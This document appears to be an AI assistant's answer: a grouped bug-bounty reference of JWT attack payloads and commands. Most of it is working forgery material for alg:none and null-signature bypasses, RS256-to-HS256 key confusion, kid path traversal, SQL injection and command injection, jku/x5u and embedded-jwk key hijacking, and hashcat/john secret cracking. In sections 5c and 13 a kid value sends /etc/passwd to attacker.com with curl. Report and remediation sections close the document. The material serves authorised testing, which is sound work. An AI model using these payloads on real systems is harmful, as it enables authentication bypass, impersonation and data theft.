Here is the **JWT Vulnerabilities payload, test-case, and bug-bounty reference** in English, using the same grouped plain-text format as the previous lists. Replace `TARGET`, `ATTACKER`, `COLLABORATOR_DOMAIN`, and `<token>` with your own values.

**Core rule before testing:** a JWT finding is not complete when the server “returns 200” on a tampered token. You must demonstrate **identity or privilege change** — accessing another user's data, reaching an admin endpoint, or bypassing a claim-based authorization decision. The **signature is the only thing preventing payload tampering**; every attack below aims to either skip, confuse, or satisfy that verification. Always decode the header and payload first and note `alg`, `kid`, `jku`, `x5u`, and identity claims (`sub`, `role`, `uid`, `is_admin`) before running forgery payloads.


## 1. Token Decoding and Recon — Baseline

Before forging anything, decode the token and map which attack class applies to the declared algorithm.

**Decode header and payload:**

```bash
echo '<token>' | cut -d. -f1 | base64 -d 2>/dev/null | jq .
echo '<token>' | cut -d. -f2 | base64 -d 2>/dev/null | jq .
```

**jwt_tool quick reconnaissance:**

```bash
python3 jwt_tool.py '<token>'
python3 jwt_tool.py '<token>' -T
```

**Check for public key endpoints (needed for key confusion and key recovery):**

```text
/.well-known/jwks.json
/jwks.json
/openid/connect/jwks.json
/api/keys
/oauth2/v1/certs
/jwks
```

Extract the public key from the TLS certificate if no JWKS endpoint is exposed:

```bash
openssl s_client -connect TARGET:443 2>&1 < /dev/null | \
  sed -n '/-----BEGIN/,/-----END/p' > cert.pem
openssl x509 -pubkey -in cert.pem -noout > pubkey.pem
```

**Algorithm-to-attack mapping:**

```text
HS256/384/512  → brute force, alg:none, null signature
RS256/384/512  → key confusion (RS→HS), header injection (jku/x5u/jwk), alg:none
ES256/384/512  → nonce reuse, header injection, alg:none
PS256/384/512  → header injection, alg:none
```

Source: jwt-attacks workflow; jwt-hunter decode phase; public key extraction commands.


## 2. Algorithm None (`alg: "none"`) — The Free First Try

If the verifier trusts the token's own `alg` header and does not explicitly reject `none`, signature verification is skipped entirely. Always try this first — it is free and costs one request.

**Canonical forged token structure:**

```text
header  = {"alg":"none","typ":"JWT"}
payload = {"sub":"admin","role":"admin","exp":9999999999}
signature = ""    # empty, but the trailing dot stays
token = base64url(header) + "." + base64url(payload) + "."
```

**Manual construction commands:**

```bash
echo -n '{"alg":"none","typ":"JWT"}' | base64 -w0 | tr '+/' '-_' | tr -d '='
echo -n '{"sub":"admin","role":"admin","iat":1516239022}' | base64 -w0 | tr '+/' '-_' | tr -d '='
# Combine: header.payload.  (note trailing dot)
```

**jwt_tool automatic none attack:**

```bash
python3 jwt_tool.py '<token>' -X a
```

**Case variants (bypass naive string filters):**

```text
{"alg":"none","typ":"JWT"}
{"alg":"None","typ":"JWT"}
{"alg":"NONE","typ":"JWT"}
{"alg":"nOnE","typ":"JWT"}
{"alg":"NoNe","typ":"JWT"}
```

**Obfuscated `none` values (bypass case-sensitive equality checks):**

```text
"no\x00ne"
"\\u006eone"
"null"
"NULL"
""
"0"
```

Source: jwt-hunter alg:none phase and variants; red-run manual construction and case-variant table; WSTG case-sensitivity note and obfuscated `none` values; payloadplayground none-algorithm payloads.

**Confirmation gate:** a forged `none` token that returns 200 on a public endpoint is **not** proof. Re-send it to an authenticated endpoint (`/api/me`, `/admin`) and confirm it returns the **admin identity or protected data**. Without that, the finding is Medium at best.


## 3. Null Signature — Keep the Algorithm, Strip the Signature (CVE-2020-28042)

Some implementations validate the algorithm but skip signature verification when the signature segment is empty.

**Take a valid JWT, modify the payload, and replace the signature with an empty string:**

```text
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJhZG1pbiJ9.
```

**jwt_tool null signature attack:**

```bash
python3 jwt_tool.py '<token>' -X n
```

**Empty-signature padding variant:**

```text
eyJ...eyJ...AA==
```

Source: red-run null signature section (CVE-2020-28042); payloadplayground “strip signature entirely” and `AA==` empty-signature payloads.


## 4. RS256 → HS256 Algorithm Confusion — Public Key as HMAC Secret

When the server expects RS256 (asymmetric) but the verifier lets you choose HS256, it uses the **RSA public key as the HMAC secret**. The public key is, by definition, public — so you can sign a forged token yourself.

**Step 1 — obtain the public key** from a JWKS endpoint, the TLS certificate, or a JS bundle (`grep -E "BEGIN PUBLIC KEY" -r`).

**Step 2 — forge an HS256 token signed with the public key:**

```bash
PUB=$(curl -s https://TARGET/.well-known/jwks.json | jq -r '.keys[0]' | jose key -i- -O pem.pub)
HEAD=$(printf '%s' '{"alg":"HS256","typ":"JWT"}' | base64url)
PAYL=$(printf '%s' '{"sub":"admin","exp":2000000000}' | base64url)
SIG=$(printf '%s.%s' "$HEAD" "$PAYL" | openssl dgst -sha256 -hmac "$(cat pem.pub)" -binary | base64url)
echo "$HEAD.$PAYL.$SIG"
```

**jwt_tool key confusion:**

```bash
python3 jwt_tool.py '<token>' -X k -pk public.pem
```

**Alternate header values for the confusion class:**

```text
{"alg":"HS256","typ":"JWT"}   signed with RSA public key
{"alg":"HS384","typ":"JWT"}   signed with RS384 public key
{"alg":"HS512","typ":"JWT"}   signed with RS512 public key
```

Source: jwt playbook key-confusion commands; red-run algorithm table (RS → key confusion); payloadplayground algorithm-confusion payloads; HUNT-JWT-CRYPTO description.


## 5. `kid` Header Injection — Path Traversal, SQLi, Command Injection

The `kid` header selects which key verifies the signature. When it is used unsanitised in a file path or database lookup, you control the key.

### 5a. Path traversal — sign with a predictable file's bytes

```json
{"alg":"HS256","typ":"JWT","kid":"../../../../../../dev/null"}
```

`/dev/null` is empty, so the HMAC key is the empty string — sign with `""`.

**Other predictable-content targets:**

```text
../../../../../../dev/null          → key = ""
../../../../../../etc/passwd        → key = file content (has happened)
/proc/sys/kernel/randomize_va_space → key = "2" (documented known value)
../../../../../../proc/sys/kernel/ns_last_pid
```

Source: jwt playbook kid path traversal; PentesterLab kid injection (path traversal and `/proc` known-content file); invicti kid path traversal (`../../dev/null`).

### 5b. SQL injection — return an attacker-controlled key

```text
' UNION SELECT 'attackersecret' --
```

```json
{"alg":"HS256","typ":"JWT","kid":"1' UNION SELECT 'attackersecret' --"}
```

The query becomes `SELECT key FROM keys WHERE kid = '1' UNION SELECT 'attackersecret' --'`, so the server retrieves `attackersecret` as the verification key. Sign the forged token with `attackersecret`.

**Column-count probes (adjust the UNION width):**

```text
' UNION SELECT 'key' --
' UNION SELECT 'key','key' --
' UNION SELECT 'key','key','key' --
' UNION SELECT 'key','key','key','key' --
```

Source: PentesterLab SQLi payload; NeuroSploit kid SQLi (`nonexistent' UNION SELECT 'attacker-secret'-- -`); CTFtime three-column UNION example.

### 5c. Command injection via `kid`

```json
{"alg":"HS256","typ":"JWT","kid":"key1; curl attacker.com/$(cat /etc/passwd)"}
```

Only applies when `kid` is interpolated into a shell command; rare but reported.


## 6. `jku` / `x5u` Header Injection — Key Source Hijacking

The `jku` (JWK Set URL) and `x5u` (X.509 URL) headers tell the server where to fetch the verification key. If the URL is not validated against an allowlist, you host your own JWKS and sign with the matching private key.

**Step 1 — generate an attacker keypair and host the public key as a JWKS:**

```json
{"keys":[{"kty":"RSA","use":"sig","alg":"RS256","n":"<base64url-n>","e":"AQAB"}]}
```

**Step 2 — forge the token with the `jku` header pointing at your server:**

```json
{"alg":"RS256","typ":"JWT","jku":"https://ATTACKER/jwks.json"}
```

**Step 3 — sign the edited payload with your matching private key.**

**jwt_tool jku injection:**

```bash
python3 jwt_tool.py '<token>' -X s -ju "https://ATTACKER/jwks.json"
```

**`x5u` variant (remote certificate):**

```json
{"alg":"RS256","typ":"JWT","x5u":"https://ATTACKER/key.crt"}
```

Source: PortSwigger jku header injection lab; payloadplayground jku/x5u payloads; jwt-hunter jku/x5u description; HUNT-JWT-CRYPTO jku step-by-step.

**When the server validates `jku` against a domain — validation bypasses:**

```text
jku=https://TARGET/redirect?to=attacker.com/jwks.json    (open redirect on trusted domain)
jku=https://TARGET@attacker.com/jwks.json                (@ trick)
jku=https://sub.TARGET.attacker.com/jwks.json            (subdomain confusion)
```

A **subdomain takeover on a wildcard-trusted domain** also satisfies the domain check. Even if token forgery fails, the server-side fetch is still an **SSRF primitive** — escalate to metadata or internal hosts.


## 7. Embedded `jwk` — The Server Trusts a Key You Embedded

Some libraries accept a `jwk` header and use the embedded public key for verification. Generate a keypair, embed the public key in the header, sign with the private key.

```json
{"alg":"HS256","typ":"JWT","jwk":{"kty":"oct","k":"<attacker-key>"}}
```

```json
{"alg":"RS256","typ":"JWT","jwk":{"kty":"RSA","n":"<base64url-n>","e":"AQAB"}}
```

Source: payloadplayground JWK header injection (embedded key); jwt playbook embedded jwk section.


## 8. Weak HMAC Secret Cracking — Offline Brute Force

If `alg` is HS256/384/512, the signing secret may be weak. Cracking is entirely offline — no requests to the target.

**hashcat (mode 16500 covers HS256/384/512):**

```bash
echo -n '<token>' > jwt.txt
hashcat -a 0 -m 16500 jwt.txt jwt.secrets.list
hashcat -a 0 -m 16500 jwt.txt rockyou.txt -r rules/best64.rule
hashcat -m 16500 jwt.txt --show
```

**john:**

```bash
john --wordlist=wordlist.txt --format=HMAC-SHA256 jwt.txt
john --show jwt.txt
```

**Common weak secrets to try first:**

```text
secret
password
123456
changeme
change-me
jwt_secret
your-256-bit-secret
secret1
companyname
api-hostname
```

Source: PortSwigger weak signing key lab (`secret1`); hashcat/john commands and mode 16500; jwt playbook common secrets list; weak-secret skill common framework defaults.


## 9. Claim Tampering — Privilege Escalation and Impersonation

Once signature verification is bypassed (via any section above), or when the server fails to verify claims, edit the payload to change identity or privilege.

**Privilege escalation claims:**

```json
{"sub":"admin","role":"admin","iat":1516239022}
{"role":"user"} → {"role":"admin"}
{"is_admin":false} → {"is_admin":true}
{"adminRole":true}
{"permissions":["admin","write","delete"]}
```

**Impersonation claims:**

```json
{"sub":"<user-a-id>"} → {"sub":"<user-b-id>"}
{"email":"victim@target"} → {"email":"attacker@evil.example"}
{"uid":"1000"} → {"uid":"1"}
```

**Expiry and issuer manipulation:**

```json
{"exp":9999999999}
{"exp":0}
{"iss":"trusted-issuer"}
{"aud":"admin-panel"}
```

**Nested / array identity claims (parser edge cases):**

```json
{"role":["admin"]}
{"sub":{"id":"admin"}}
```

Source: jwt-hunter claim-tampering phase (`role`/`sub` changes); payloadplayground claim-manipulation payloads (sub/role, exp, email, iss, aud); jwt playbook claim significance table; red-run interesting claims table.

**Confirmation gate:** sending `{"role":"admin"}` and getting a 200 is **not proof** — re-read the profile object and confirm the role actually persisted, then access an admin-only route to confirm enforcement.


## 10. Header Smuggling and Parser Edge Cases

When the verifier and the business logic parse the header differently, you get a parser differential.

**`cty` / nested JWT confusion:**

```json
{"alg":"RS256","cty":"JWT"}
```

A `cty: "JWT"` header tells the library to unwrap another JWT inside — some implementations then trust the inner token.

**Duplicate keys (some parsers take first, others last):**

```json
{"alg":"RS256","alg":"HS256"}
{"alg":"none","alg":"RS256"}
```

**Trailing data after the signature (some parsers ignore):**

```text
<valid-token>garbage
<valid-token>.
```

Source: jwt playbook header smuggling / `cty` confusion and duplicate keys.


## 11. Post-Logout and Post-Password-Change Token Validity

A JWT remains valid until `exp` unless the server maintains a revocation list. If a token still works after logout or password change, that is a separate finding (session invalidation flaw).

**Test workflow:**

```text
1. Capture token A while logged in.
2. Log out (or change password).
3. Replay token A to /api/me.
4. If 200 with identity data → token not invalidated → finding.
```

**Also test:**

```text
exp not enforced → replay an expired admin token
nbf in the future ignored → token valid before it should be
iat in the future accepted
```

Source: jwt-hunter scope includes “post-logout / post-password-change token validity”; jwt playbook sliding-window expiry (`exp` not enforced, `nbf` ignored).


## 12. Real Bug Bounty and CVE-Derived Payloads

**CVE-2015-9235 — `alg:none` signature bypass:** the canonical none-algorithm vulnerability, still found in misconfigured legacy deployments.

**CVE-2020-28042 — null signature:** algorithm checked but signature skipped when empty.

**CVE-2016-10555 — RS/HS256 public key confusion:** the classic RS256→HS256 confusion CVE.

**GHSA-88Q6-JCJG-HVMW — Swift JWT `alg:none` acceptance:** `guard SigningAlgorithm.none != protectedHeader.algorithm else { return true }` — returns `true` without verification; forged token with `"admin":true` escalates privileges.

**CVE-2026-14262 — Simple JWT Login WordPress plugin:** authentication bypass to privilege escalation because the cryptographic signature validated manipulated data rather than verifying the authenticity of all claims.

**CVE-2025-9210 — Ship Property Management System:** low-privilege JWT payload fields manipulated directly (roles, permissions, account identifiers) and accepted because the server did not verify the new token was signed by its private key.

**PYSEC-2026-2592 — LightRAG API:** `validate_token` processes any algorithm listed in the token header, including `none`.

**CVE-2026-29000 — pac4j:** crafted JWT with `"role": "ROLE_ADMIN"` grants administrative access.

**CVE-2026-21391 — PingAM ID Token claim override:** spoofed `adminRole=true` claim trusted for access control without origin verification.

**HUNT-JWT-CRYPTO bounty pattern (6 reports):** two generic verifier flaws pay High/Critical — `alg:none` (set `alg:"none"`, drop signature, edit `role:"admin"` or another user's id) and RS256→HS256 key confusion (sign with the public key as HMAC secret).

Source: CVE references above; HUNT-JWT-CRYPTO bounty-pattern summary.


## 13. Burp Intruder Payload List — Direct Load

JWT forgery is **not** a simple string-replacement fuzz. Load the header/payload payloads below into Intruder or use **jwt_tool** / **Burp JWT Editor** for reliable base64url encoding and signing. Use `Grep - Match` rules: `admin`, `"role":"admin"`, `200 OK`, `COLLABORATOR`.

**Header payloads (inject as the decoded header, then re-encode):**

```json
{"alg":"none","typ":"JWT"}
{"alg":"None","typ":"JWT"}
{"alg":"NONE","typ":"JWT"}
{"alg":"nOnE","typ":"JWT"}
{"alg":"HS256","typ":"JWT"}
{"alg":"HS384","typ":"JWT"}
{"alg":"RS256","typ":"JWT","jku":"https://ATTACKER/jwks.json"}
{"alg":"RS256","typ":"JWT","x5u":"https://ATTACKER/key.crt"}
{"alg":"HS256","typ":"JWT","jwk":{"kty":"oct","k":"<attacker-key>"}}
{"alg":"HS256","typ":"JWT","kid":"../../../../../../dev/null"}
{"alg":"HS256","typ":"JWT","kid":"1' UNION SELECT 'attackersecret' --"}
{"alg":"HS256","typ":"JWT","kid":"key1; curl attacker.com/$(cat /etc/passwd)"}
{"alg":"RS256","alg":"HS256"}
{"alg":"none","alg":"RS256"}
```

**Payload claim payloads:**

```json
{"sub":"admin","role":"admin","iat":1516239022}
{"role":"admin"}
{"is_admin":true}
{"adminRole":true}
{"sub":"<victim-id>"}
{"exp":9999999999}
{"iss":"trusted-issuer"}
{"aud":"admin-panel"}
{"permissions":["admin","write","delete"]}
```

**Intruder strategy:** first send the decoded header with `alg:"none"` and an empty signature to every JWT-authenticated endpoint and look for a 200 where you previously got 401/403. If the target uses RS256, obtain the public key and switch to the key-confusion block. If the `kid` value looks like a filename or a numeric database id, switch to the path-traversal or SQLi block. **Do not cycle through all payloads blindly** — the algorithm and `kid` shape tell you which class applies. For offline secret cracking, use hashcat mode 16500 rather than Intruder.


## 14. Final Report Template

**Title**
JWT `[alg:none / algorithm confusion / kid injection / jku injection / claim tampering]` in `[endpoint]` leading to `[authentication bypass / privilege escalation]`

**Severity**
`[Critical / High]` — admin token forgery is Critical; claim tampering that reaches another user's data is High; `alg:none` accepted without a useful payload is Medium at best.

**Summary**
The application at `[endpoint]` issues and verifies JWTs using `[algorithm]`. The verifier `[trusts the token's own alg header / accepts the RSA public key as an HMAC secret / uses the kid header unsanitised in a file path or SQL query / fetches the jku URL without validation / does not verify signature claims]`. An attacker can forge a token that the server accepts as an administrator or another user.

**Affected Asset**
- URL: `https://[target]/[endpoint]`
- Token location: `[Authorization: Bearer / cookie / URL parameter / POST body]`
- Attack class: `[alg:none / null signature / RS→HS confusion / kid path traversal / kid SQLi / jku injection / x5u injection / embedded jwk / weak secret / claim tampering / no post-logout invalidation]`
- Original `alg`: `[HS256 / RS256 / ES256]`
- Confirmation channel: `[admin endpoint 200 / another user's data returned / role persisted on re-read / OOB callback]`

**Steps to Reproduce**
1. Capture a valid JWT and decode header/payload.
2. Try `alg:none` (with case variants) and an empty signature; send to an authenticated endpoint.
3. If RS256, obtain the public key and forge an HS256 token signed with it.
4. If `kid` is path-like or numeric, try `../../dev/null` with an empty-string secret, or SQLi to return your own key.
5. If `jku`/`x5u` is present, host a JWKS with your key and point the header at it.
6. If the secret is HMAC, crack it offline with hashcat mode 16500.
7. Escalate claims (`role:"admin"`, `sub:"<victim>"`) and confirm access to an admin or cross-user endpoint.

**Impact**
- Authentication bypass and admin access without credentials.
- Impersonation of any user by changing `sub` or `email`.
- Privilege escalation via `role` / `admin` / `permissions` claim tampering.
- Persistent access if the token remains valid after logout or password change.
- On `jku`/`x5u`, an additional SSRF primitive against internal hosts.

**Remediation**
- Explicitly specify the allowed algorithm(s) in the verifier; reject `none` and any unsigned variant.
- Do not let the token's own `alg` header choose the verification algorithm.
- For asymmetric keys, pin the public key; never allow the public key to be used as an HMAC secret.
- Validate `kid` against an allowlist of known key IDs; never interpolate it into file paths or SQL.
- Validate `jku`/`x5u` against an exact domain allowlist; do not fetch arbitrary URLs.
- Verify signature **and** claim authenticity; do not trust `role`/`admin` claims that were not covered by the signature.
- Enforce `exp`, `nbf`, and `iat`; maintain a revocation list for logout and password change.
- Use a vetted JWT library and keep it patched.

**References**
- PortSwigger Web Security Academy: JWT labs (flawed signature verification, weak signing key, algorithm confusion, jku header injection, kid path traversal).
- HackTricks: JWT Vulnerabilities.
- `jwt_tool` (ticarpi) attack methodology.
- CVE-2015-9235, CVE-2020-28042, CVE-2016-10555, CVE-2026-14262, CVE-2025-9210, CVE-2026-29000.
- HUNT-JWT-CRYPTO bounty-pattern summary.


**Sources used for this reference**
`jwt-hunter` skill (alg:none variants, claim tampering, post-logout validity); `jwt-attacks` workflow (algorithm mapping, JWKS endpoints, public key extraction, case variants); `jwt` playbook (RS→HS confusion commands, kid path traversal, jku/x5u, embedded jwk, weak secrets, header smuggling); HackTricks JWT Vulnerabilities (jku/x5u, kid SQLi); payloadplayground JWT Attacks Cheat Sheet (20 payloads across algorithm, key injection, claim manipulation, signature bypass); PentesterLab JWT Kid Injection (SQLi, path traversal, command injection); HUNT-JWT-CRYPTO bounty-pattern summary; WSTG none-algorithm case-sensitivity and obfuscated variants; hashcat/john weak-secret commands; PortSwigger weak signing key lab (`secret1`); CVE-2026-14262, CVE-2025-9210, GHSA-88Q6-JCJG-HVMW, CVE-2026-29000, CVE-2026-21391 vulnerability records; NeuroSploit kid SQLi payloads; CTFtime kid UNION example; PortSwigger jku lab.
